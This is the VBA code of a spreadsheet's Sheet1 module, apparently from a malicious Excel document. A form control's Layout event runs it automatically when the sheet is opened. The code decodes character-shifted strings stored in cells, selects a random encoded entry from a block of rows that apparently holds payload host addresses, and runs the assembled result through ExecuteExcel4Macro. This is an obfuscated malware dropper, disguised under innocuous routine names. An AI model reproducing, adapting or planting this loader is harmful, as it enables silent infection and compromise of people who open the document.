Attribute VB_Name = "Sheet1"
Attribute VB_Base = "0{00020820-0000-0000-C000-000000000046}"
Attribute VB_GlobalNameSpace = False
Attribute VB_Creatable = False
Attribute VB_PredeclaredId = True
Attribute VB_Exposed = True
Attribute VB_TemplateDerived = False
Attribute VB_Customizable = True
Attribute VB_Control = "formsA, 1, 0, MSForms, Frame"
Sub intuis()
ko = ""
End Sub
Sub printerSave()
Dim s As String
d1 = rs(Int((8 - 6 + 1) * Rnd + 6))
d2 = rs(Int((8 - 6 + 1) * Rnd + 6))
d3 = rs(Int((8 - 6 + 1) * Rnd + 6))
For i = 1112 To 1116
Do
   fl = de(Cells(i, 1), Int((4 - 1 + 1) * Rnd + 1))
   Loop Until Right(fl, 1) = ")"
   s = fl
   ExecuteExcel4Macro (repl("$", d3, "X", GSs, repl(";", d1, "'", d2, s)))

   fl = ""
Next
End Sub
Function GSs()
Dim urs As String, f As Integer
g = 720: gg = 1008
i = Int((gg - g + 1) * Rnd + g)
For j = 1 To 4
If IsEmpty(Cells(i, j)) = 0 Then
urs = Cells(i, j)
f = j
Exit For
End If
Next
GSs = de(urs, f)
End Function
Function de(a As String, b As Integer) As String
Dim ab() As Byte
ab = StrConv(a, vbFromUnicode)
For Each s In ab
de = de & Chr(s + b)
Next
End Function
Function rs(Length As Long) As Variant
Dim X As Long
For X = 1 To Length
rs = rs & [MID("0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz",RANDBETWEEN(1,62),1)]
Next
End Function
Function repl(a1, a2, a3, a4, y As String)
repl = Replace(y, a1, a2): repl = Replace(repl, a3, a4)
End Function

Private Sub formsA_Layout()
printerSave
End Sub
